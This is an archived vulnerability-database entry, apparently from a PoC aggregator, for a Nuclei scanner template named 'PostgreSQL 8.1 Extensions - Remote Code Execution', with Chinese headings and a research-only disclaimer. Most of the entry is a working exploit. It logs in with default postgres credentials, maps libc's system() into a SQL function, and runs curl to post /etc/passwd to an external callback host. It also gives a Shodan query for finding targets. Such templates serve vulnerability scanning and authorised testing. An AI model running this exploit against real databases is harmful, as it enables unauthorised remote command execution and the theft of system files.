---
title: 'pgsql-extensions-rce: PostgreSQL 8.1 Extensions - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: postgresql
product: PostgreSQL 8.1
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/misconfiguration/pgsql/pgsql-extensions-rce.yaml
biupoc_url: https://poc.biu.life/ti/ohG1xw_M8qeB6eozQjGtfLf_i6AEei52bS8i3ZabgRQjZRCTqKmRRBKM8kNPoaZGb6P96BHJmHCA8hkhqBxPj548qnaHCCZay7iTo03rfvan038MGfs
references:
- https://github.com/b4rdia/HackTricks/blob/master/pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-extensions.md
- https://knowledge.dhound.io/security-practices/exploitation/rce-with-postgresql-extensions
- https://hacktricks.wiki/en/pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-extensions.html
- https://srcincite.io/blog/2020/06/26/sql-injection-double-uppercut-how-to-achieve-remote-code-execution-against-postgresql.html
- https://www.dionach.com/blog/postgresql-9-x-remote-command-execution/
---

# pgsql-extensions-rce: PostgreSQL 8.1 Extensions - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ohG1xw_M8qeB6eozQjGtfLf_i6AEei52bS8i3ZabgRQjZRCTqKmRRBKM8kNPoaZGb6P96BHJmHCA8hkhqBxPj548qnaHCCZay7iTo03rfvan038MGfs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PostgreSQL 8.1
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PostgreSQL allows for extensions, which are modules providing extra functionality like functions, operators, or types. Starting from version 8.1, these extensions must be compiled with a special header for compatibility with PostgreSQL's extension mechanism.

## PoC

```yaml
id: pgsql-extensions-rce

info:
  name: PostgreSQL 8.1  Extensions - Remote Code Execution
  author: pussycat0x
  severity: high
  description: |
    PostgreSQL allows for extensions, which are modules providing extra functionality like functions, operators, or types. Starting from version 8.1, these extensions must be compiled with a special header for compatibility with PostgreSQL's extension mechanism.
  reference:
    - https://www.dionach.com/postgresql-9-x-remote-command-execution/
    - https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/PostgreSQL%20Injection.md#using-libcso6
    - https://hacktricks.boitatech.com.br/pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-extensions
  metadata:
    verified: true
    max-request: 1
    shodan-query: "product:\"PostgreSQL\""
  tags: postgresql,js,network,rce,vuln
javascript:
  - pre-condition: |
      isPortOpen(Host,Port);
    code: |
      const postgres = require('nuclei/postgres');
      const client = new postgres.PGClient;
      const collab = shurl
      const qry = ["CREATE OR REPLACE FUNCTION system(cstring) RETURNS int AS '/lib/x86_64-linux-gnu/libc.so.6', 'system' LANGUAGE 'c' STRICT;", "SELECT system('curl -X POST -d @/etc/passwd "+ collab +"');"];
      for (const x of qry){
        connected =  client.ExecuteQuery(Host, Port, User, Pass, Db, x);
        Export(connected);
      }

    args:
      Host: "{{Host}}"
      Port: 5432
      User: "{{usernames}}"
      Pass: "{{password}}"
      Db: "{{database}}"
      shurl: http://{{interactsh-url}}

    payloads:
      usernames:
        - postgres
      database:
        - postgres
      password:
        - postgres

    attack: clusterbomb

    matchers:
      - type: regex
        part: interactsh_request
        regex:
          - "root:[x*]:0:0:"
# digest: 4a0a00473045022029fbee62d4303d955d1fa9063b92868d3820f996a8c1d276739557cce78ead2c0221009627114a35e609d468ab86acd62f7a4e622c4c2c9715fca1a30d5d4db93d0a65:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pgsql-extensions-rce-postgresql-8-1-extensions-remote-code-execution.yaml`](../../pocs/2025/2025_pgsql-extensions-rce-postgresql-8-1-extensions-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/misconfiguration/pgsql/pgsql-extensions-rce.yaml
- https://github.com/b4rdia/HackTricks/blob/master/pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-extensions.md
- https://knowledge.dhound.io/security-practices/exploitation/rce-with-postgresql-extensions
- https://hacktricks.wiki/en/pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-extensions.html
- https://srcincite.io/blog/2020/06/26/sql-injection-double-uppercut-how-to-achieve-remote-code-execution-against-postgresql.html
- https://www.dionach.com/blog/postgresql-9-x-remote-command-execution/
